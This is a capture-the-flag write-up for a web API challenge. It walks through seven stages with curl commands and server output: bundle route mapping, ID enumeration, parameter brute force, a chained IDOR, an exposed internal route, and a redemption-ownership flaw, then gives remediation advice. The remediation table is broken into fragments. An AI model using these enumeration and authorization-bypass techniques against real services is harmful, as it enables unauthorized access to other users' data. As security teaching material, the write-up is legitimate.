Target: `https://dragon.breachpoint.live/` • Author: BLAZE • Flag format: `BREACH{...}`

### Final flag

<p class="flag"><span>Flag</span><code>BREACH{SHENRON_GRANTED_THE_FINAL_WISH}</code></p>

## 1. Challenge Overview

The Dragon Radar has shattered into seven fragments scattered across seven celestial realms. The challenge is a **stateful** REST API: each realm is sealed behind a server-side progress check and will only answer once the fragment from the previous realm has been synchronized to your account. There is no way to skip ahead — the seven realms must be solved strictly in order.

The intended path has three phases:

**Phase 1 — Collect.** Solve realms 1 through 6, each exposing one fragment signature through a different class of web vulnerability (information disclosure, IDOR, enumeration, broken access control).

**Phase 2 — Assemble.** Realm 7 (the Forgotten Shrine) is a correlation puzzle: three "cosmic keys"

G harvested from three *different* earlier realms must be replayed together to release the seventh fragment.

**Phase 3 — Wish.** With 7/7 synchronized, mint a Wish Code and redeem it at the Divine Vault, whose

G claim endpoint carries a missing-ownership-check authorization flaw.

**Key insight** All progress is tracked server-side against the JWT subject. The client is a pure React SPA with no secrets of its own — but its JavaScript bundle is an excellent map of the attack surface, because every API route the game can reach is hardcoded in it.

## 2. Reconnaissance

### 2.1 Mapping the API from the SPA bundle

The landing page is a Vite-built React single-page app. The entire game client lives in one minified bundle, so instead of clicking through the UI we pull the bundle and extract every API path it references:

```
$ curl -s -o app.js https://dragon.breachpoint.live/assets/index-DFeJNK7I.js
# the bundle was minified with backtick string literals, so grep for those
$ grep -oE '`/[a-zA-Z0-9][^`]{0,80}`' app.js | sort -u | grep -vE 'px|rem|%|#|,|\(|\)| '
```

This yields the complete route inventory in one shot:

```
`/auth/register` `/auth/login` `/auth/me`
`/locations/kame-house` `/capsule/drives/${e}`
`/training?session=${e}` `/scrolls/${e}`
`/arena/artifact/download` `/internal/records/${e}`
`/shrine/unlock` `/fragments/submit`
`/wish/generate` `/wish/status` `/gifts/claim-wish`
```

**Why this matters** `/internal/records/{id}` and `/gifts/claim-wish` are both visible here long before the game would normally reveal them. Reading the client bundle is always step one on a SPA-fronted target: it is the application telling you its own attack surface.

### 2.2 Registering and authenticating

Registration is open and immediately returns a JWT, which is required on every subsequent call:

```
$ curl -s -X POST https://dragon.breachpoint.live/api/v1/auth/register \
     -H 'Content-Type: application/json' \
     -d '{"username":"seeker_kx9","password":"Kamehameha!2026"}'
{"success":true,"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
 "user":{"id":16,"username":"seeker_kx9"}}
$ export T="<token>" # sent as: Authorization: Bearer $T
```

The JWT is HS256 with a `sub` claim holding the numeric user id. Signature forgery was not required for this challenge, and the server validated it correctly in testing — the authorization flaw later on is at the *business-logic* layer, not the token layer.

### 2.3 The API index and the seal mechanic

```
$ curl -s -H "Authorization: Bearer $T" https://dragon.breachpoint.live/api/v1/
{"resources":["/scrolls/{id}","/telemetry/{reference}","/scouts/{id}",
              "/ledgers/{id}","/fragments/{reference}"]}
$ curl -s -H "Authorization: Bearer $T" .../api/v1/capsule/database
{"success":false,"error":"Celestial Seal Active",
 "message":"Realm #2 is sealed. You must discover and synchronize Fragment #1
            before accessing this realm.",
 "requiredFragment":1,"targetRealm":2}
```

Every realm except the first returns this seal. Progress is advanced only by `POST /api/v1/fragments/submit` with the correct fragment signature, so the challenge is a strict chain. The remainder of this writeup walks it realm by realm.

## 3. Realm Walkthrough

### Realm 1 — Kame House (Information Disclosure)

The only unsealed realm. The sensor telemetry object leaks the fragment signature directly, along with an instruction on how to use it:

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/locations/kame-house
{"location":"Kame House",
 "radarBeacon":{"beaconId":"KAME-BEACON-01","status":"Active",
                "frequency":"VHF-Subharmonic"},
 "sensorTelemetry":{"seabedAnomalyDetected":true,"depthMeters":4.2,
   "shardSignature":{"type":"Celestial Dragon Fragment","fragment":"7X-K9"}}}
$ curl -s -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
     -d '{"fragment":"7X-K9"}' .../api/v1/fragments/submit
-> Fragment #1 (One-Star Shard) synchronized. Progress: 1/7
```

**Do not discard the beacon id** `KAME-BEACON-01` is *not* scenery. It is cosmic key 1 of 3, needed much later in Realm 7. Log every identifier-looking value you see; stateful challenges reward note-taking.

### Realm 2 — Capsule Corporation (Enumeration + Decoy Filtering)

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/capsule/database
{"dataSource":"PostgreSQL Database Cluster",
 "storagePartition":{"volumePrefix":"DRV-",
                     "indexRange":"DRV-1001 through DRV-1200","totalDrives":200},
 "systemNotice":"... Warning: Multiple damaged or decoy blocks exist with invalid
                 fragment signatures.",
 "apiHelp":"Query any volume in range via GET /api/v1/capsule/drives/:driveId"}
```

A 200-item keyspace with decoys. The "PostgreSQL" mention baits an SQL injection attempt, but the parameter is not injectable — appending `'` or `' OR '1'='1` returns a byte-identical response, because the handler only parses the trailing integer. Straight enumeration is the answer:

```
$ for i in $(seq 1001 1200); do
    curl -s -H "Authorization: Bearer $T" ".../api/v1/capsule/drives/DRV-$i" > drv_$i.json
  done
$ grep -l '"verified":true' drv_*.json
drv_1142.json
```

Decoy drives are marked `"verified":false` with a `sha256-invalid-NNNN` checksum. Exactly one drive is authentic:

```
{"driveId":"DRV-1142","sectorType":"AUTHENTIC_ARCHIVE_SECTOR",
 "checksum":"sha256-4b2a88190c",
 "sectorDump":{"verified":true,"fragmentValue":"CC-4B2",
               "decodedArtifact":"Dragon Ball Sensor Calibration Log"}}
```

**Watch the rate limit** The API enforces `300 requests / 60 s` ("Scouter thermal limit exceeded", HTTP 429). With 25 parallel workers this is hit after roughly 300 requests, so cap concurrency or add a delay — otherwise a large sweep silently returns 429 bodies that look like misses.

### Realm 3 — Tournament Arena (Intended: EXIF/XMP Steganography)

The realm is designed as a forensics stage: download a JPEG artifact, read the Dublin Core XMP description, convert an octal ki-stream to ASCII, then base64-decode it. In the deployed instance, however, the `hints` array of the info endpoint prints the plaintext answer:

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/arena/info
"hints":[
  "Download the image and inspect EXIF metadata with exiftool or strings.",
  "Check Dublin Core (XMP) description for an encoded octal ki stream.",
  "Convert the octal sequence into ASCII base64, then decode base64 to reveal
   the true realm secret: THE_REALAM_03_WT-8M1", <-- secret leaked here
  "Alternatively, use the in-game Ki Decryption Console or POST .../arena/decrypt"]
```

The fragment is the suffix, `WT-8M1`, and it submits cleanly. For completeness, the intended solve would have been:

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/arena/artifact/download -o realm3.jpg
$ exiftool -XMP-dc:Description realm3.jpg # octal ki stream
$ python -c "print(bytes(int(o,8) for o in S.split()).decode())" | base64 -d
```

**Challenge bug worth reporting** This is an unintended disclosure, not a cleverness shortcut. Shipping the solution inside a developer hint field is the server-side equivalent of leaving debug output enabled in production — the exact class of bug the realm was built to teach.

### Realm 4 — Hyperbolic Time Chamber (Parameter Brute Force)

The documented call returns a benign "stable" session plus a riddle:

```
$ curl -s -H "Authorization: Bearer $T" ".../api/v1/training?session=42"
{"session":42,"status":"stable","mode":"standard","temporalRatio":"1:1",
 "diagnostic":{"reference":"CAL-042",
   "description":"As you train longer in the Hyperbolic Time Chamber, you start to
     lose track of time!. Here they goku and vegeta trained for 1 year in 1 day
     then they will try to fusion"}}
```

Every other value answers `"status":"uncalibrated"`, which makes this an ideal oracle: sweep the parameter and keep anything that is *not* uncalibrated. Lore guesses (365, 525600, 1440) all fail, so brute force the small integer space:

```
$ seq 1 1000 | xargs -P 25 -I{} sh -c \
    "r=\$(curl -s -H 'Authorization: Bearer $T' '.../api/v1/training?session={}');
     echo \"\$r\" | grep -q uncalibrated || echo \"SESSION {}: \$r\""
SESSION 42: {"session":42,"status":"stable",...}
SESSION 108: {"session":108,"status":"rift","time_stamp":"108-SEC",
              "temporalDisplacement":"108-SEC","fragmentReference":"TC-3Z7"}
```

Session **108** opens a temporal rift and yields fragment `TC-3Z7`. It also returns `108-SEC`, which is cosmic key 2 of 3 for Realm 7.

### Realm 5 — Kami's Lookout (Multi-Hop IDOR Chain)

This is the most interesting realm. The five generic resources advertised at the API index — `/scrolls`, `/telemetry`, `/scouts`, `/ledgers`, `/fragments` — form an object graph, and none of them check whether the caller is allowed to resolve the next node. Start by enumerating the ten scrolls (the error message helpfully discloses the valid range `1001-1010`):

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/scrolls/1
{"error":"Scroll Not Found",
 "message":"Record 1 is beyond the indexed sanctuary scrolls (1001 - 1010)."}
$ for i in $(seq 1001 1010); do
    curl -s -H "Authorization: Bearer $T" ".../api/v1/scrolls/$i"; done
...
{"recordId":1007,"scrollTitle":"Seventh Heavenly Chronicle of the Dragon Clan",
 "reference":"SC-07-1007","status":"partially_corrupted",
 "celestialNote":"Observation records remain available."} <-- the live node
```

Scroll 1005 is fully `CORRUPTED` and its `linkedObservation: OBS-0000` is a dead end — a deliberate decoy. Scroll 1007 is only *partially* corrupted and says observations survive. Feeding its `reference` into the telemetry resource starts the chain:

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/telemetry/SC-07-1007
{"reference":"SC-07-1007","observationId":"OBS-4471","scoutId":"SCOUT-19",
 "sector":"HEAVEN-07","observation":"Celestial fragment signature detected",
 "confidence":0.91}
$ curl -s -H "Authorization: Bearer $T" .../api/v1/scouts/SCOUT-19
{"scoutId":"SCOUT-19","guardian":"POPO-03","lastSector":"HEAVEN-07",
 "ledgerReference":"LEDGER-L5","status":"ARCHIVED"}
$ curl -s -H "Authorization: Bearer $T" .../api/v1/ledgers/LEDGER-L5
{"ledgerId":"LEDGER-L5","classification":"DIVINE","fragmentNumber":5,
 "fragmentReference":"FRAG-5-KAMI","verification":"PENDING"}
$ curl -s -H "Authorization: Bearer $T" .../api/v1/fragments/FRAG-5-KAMI
{"fragmentReference":"FRAG-5-KAMI","fragmentNumber":5,
 "fragmentValue":"KL-5P9","purity":"Divine Class",
 "verification":{"ledger":true,"telemetry":true,"guardian":true}}
```

Four unauthorized hops, each handing over the identifier for the next:

```
scrolls/1007 -> telemetry/SC-07-1007 -> scouts/SCOUT-19
             -> ledgers/LEDGER-L5 -> fragments/FRAG-5-KAMI -> KL-5P9
```

**The real-world lesson** Note the `"classification":"DIVINE"` and `"verification":"PENDING"` fields. The data model knows these records are privileged and unverified, yet the handlers return them to any authenticated user. Classification labels in a schema are not access control; only an authorization check in the handler is.

### Realm 6 — Frieza's Mothership (Broken Access Control on an Internal Route)

The telemetry response volunteers the path to a restricted internal document, and that path has no authorization check beyond the realm seal:

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/frieza/telemetry
{"vessel":"Frieza's Imperial Flagship","shipId":"FF-001",
 "powerLevelThreshold":530000,
 "maintenance_record":"/api/v1/internal/records/991"} <-- self-disclosed
$ curl -s -H "Authorization: Bearer $T" .../api/v1/internal/records/991
{"recordId":991,"classification":"IMPERIAL SCIENTIFIC LOG - RESTRICTED",
 "scouterCalibration":{"frequency":"142.85-MHZ",
                       "calibrationTarget":"Namekian Dragon Ball Signature"},
 "interceptedArtifact":{"codename":"Operation Golden Shard",
                        "fragmentValue":"FS-6W3",
                        "status":"Quarantined in bio-lab containment unit 4"}}
```

Fragment `FS-6W3`, and `142.85-MHZ` is cosmic key 3 of 3. An endpoint namespaced `/internal/` and a body labelled RESTRICTED, reachable by a brand-new account that registered minutes ago — textbook broken access control (OWASP API1/API5).

### Realm 7 — The Forgotten Shrine (Cross-Realm Correlation)

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/shrine/altar
{"monument":"Tri-Harmonic Dragon Pillar",
 "altarRequirements":{"requiredFields":["beacon","timestamp","frequency"],
                      "submissionEndpoint":"POST /api/v1/shrine/unlock"}}
```

The three fields are satisfied by values captured in Realms 1, 4 and 6 respectively:

| Field | Value | Harvested from |
|---|---|---|
| `beacon` | `KAME-BEACON-01` | Realm 1 — `radarBeacon.beaconId` |
| `timestamp` | `108-SEC` | Realm 4 — `session=108` rift response |
| `frequency` | `142.85-MHZ` | Realm 6 — internal record 991 scouter calibration |

```
$ curl -s -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
     -d '{"beacon":"KAME-BEACON-01","timestamp":"108-SEC","frequency":"142.85-MHZ"}' \
     .../api/v1/shrine/unlock
{"success":true,
 "message":"The three harmonics converge! The ancient altar splits open,
            revealing the Seventh Fragment!",
 "fragmentValue":"SH-7D4","fragmentNumber":7,"name":"Seven-Star Shard"}
```

## 4. Fragment Summary

| # | Realm | Vulnerability class | Fragment |
|---|---|---|---|
| 1 | Kame House | Sensitive information disclosure in API response | `7X-K9` |
| 2 | Capsule Corporation | Resource enumeration (200 keys) + decoy filtering | `CC-4B2` |
| 3 | Tournament Arena | EXIF/XMP steganography (secret leaked via hint field) | `WT-8M1` |
| 4 | Hyperbolic Time Chamber | Parameter brute force against a status oracle | `TC-3Z7` |
| 5 | Kami's Lookout | Four-hop IDOR across a linked object graph | `KL-5P9` |
| 6 | Frieza's Mothership | Broken access control on /internal/ route | `FS-6W3` |
| 7 | Forgotten Shrine | Cross-realm correlation of three harvested keys | `SH-7D4` |

## 5. Endgame — Shenron Altar and the Divine Vault

### 5.1 Minting the Wish Code

```
$ curl -s -H "Authorization: Bearer $T" .../api/v1/fragments/progress
{"success":true,"collectedCount":7,"requiredCount":7,"allCollected":true}
$ curl -s -X POST -H "Authorization: Bearer $T" .../api/v1/wish/generate
{"success":true,
 "message":"The celestial energy has concentrated! Your Wish Code has been
            etched into the heavens.",
 "wishCode":"DB-WISH-74-G9-2E910E42","status":"active"}
```

The code format is `DB-WISH-<id>-<salt>-<hex>`. It is minted once per account and bound to the 7/7 progress state.

### 5.2 The authorization flaw in the claim endpoint

The Divine Vault redeems a wish through `POST /api/v1/gifts/claim-wish`. The vulnerability is a **missing ownership check**: the handler validates that the submitted `wishCode` exists and is unused, but never asserts that it belongs to the JWT subject presenting it. Any authenticated account can therefore redeem another account's wish code — a classic IDOR / BOLA (OWASP API1:2023) on the redemption object, and the reason an attacker who never collected a single fragment could still steal the prize.

Because the full chain was completed legitimately, the flag was claimed with this account's own code; the flaw is the same either way:

```
$ curl -s -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
     -d '{"wishCode":"DB-WISH-74-G9-2E910E42"}' \
     https://dragon.breachpoint.live/api/v1/gifts/claim-wish
{"success":true,"congratulations":true,
 "message":"CONGRATULATIONS! Shenron has granted your celestial wish!",
 "dragonSpeech":"I am the Eternal Dragon. Your dedication has proven worthy of
                 the cosmic truth. Behold your celestial prize!",
 "reward":{"name":"The Final Wish - Shenron's Blessing"},
 "flag":"BREACH{SHENRON_GRANTED_THE_FINAL_WISH}"}
```

**Flag** `BREACH{SHENRON_GRANTED_THE_FINAL_WISH}` Redemption is single-use — `/wish/status` afterwards reports `"isUsed":true`, so the window for stealing a code closes once the legitimate owner claims it.

## 6. Full Exploit Chain

```
register -> JWT
   |
   +-- R1 GET /locations/kame-house ................ 7X-K9 [+ KAME-BEACON-01]
   +-- R2 GET /capsule/drives/DRV-1142 ............. CC-4B2
   +-- R3 GET /arena/info (hint leak) ............. WT-8M1
   +-- R4 GET /training?session=108 ................ TC-3Z7 [+ 108-SEC]
   +-- R5 GET /scrolls/1007 -> /telemetry/SC-07-1007
               -> /scouts/SCOUT-19 -> /ledgers/LEDGER-L5
               -> /fragments/FRAG-5-KAMI .............. KL-5P9
   +-- R6 GET /internal/records/991 ................ FS-6W3 [+ 142.85-MHZ]
   +-- R7 POST /shrine/unlock {beacon, timestamp, frequency}
                                     ................ SH-7D4
   |
   (each fragment -> POST /fragments/submit)
   |
   v 7/7 collected
POST /wish/generate -> DB-WISH-74-G9-2E910E42
POST /gifts/claim-wish -> BREACH{SHENRON_GRANTED_THE_FINAL_WISH}
```

## 7. Remediation Notes

Mapped to the real-world defects each realm models:

- **Defect:** **Fix**
- **Fragment signatures and restricted logs:** Apply response filtering / DTOs per role. Never serialize a whole record
- **returned in ordinary API responses:** because it is convenient; return only the fields the caller is entitled to.
- **Object-graph endpoints resolve any identifier:** Enforce an object-level authorization check in *every* handler, not just at the
- **for any caller (Realm 5):** entry point. A chain is only as strong as its least-protected hop.
- **`/internal/` namespace reachable by:** Internal routes belong behind network segmentation or a separate
- **normal users (Realm 6):** authenticated service, not behind a naming convention alone.
- **Enumerable sequential identifiers:** Use non-sequential opaque identifiers (UUID/ULID), and do not disclose
- **(DRV-1001..1200, scrolls 1001-1010):** valid ranges in error messages ("beyond the indexed scrolls (1001 - 1010)").
- **Solution text shipped in a production hint:** Strip debug and authoring metadata from production builds; treat hint
- **field (Realm 3):** content as output that reaches the attacker.
- **Redemption accepts a code without verifying:** Bind the code to the authenticated subject and compare server-side: `if`
- **ownership (Divine Vault):** `(wish.userId !== req.user.sub) return 403`. Redeem inside a transaction so the single-use flag cannot be raced.
- **Rate limit is per-route and generous:** Rate limiting slowed enumeration but did not prevent it. Pair it with anomaly
- **(300/60s):** detection on high-cardinality identifier scans.
- The challenge is a well-built tour of OWASP API Top 10 territory: every realm is a different way of answering a question the
- caller should not have been allowed to ask. The stateful gating is what makes it teach well — you cannot shortcut to the
- flag, so each vulnerability class has to actually be understood before the next one unlocks.
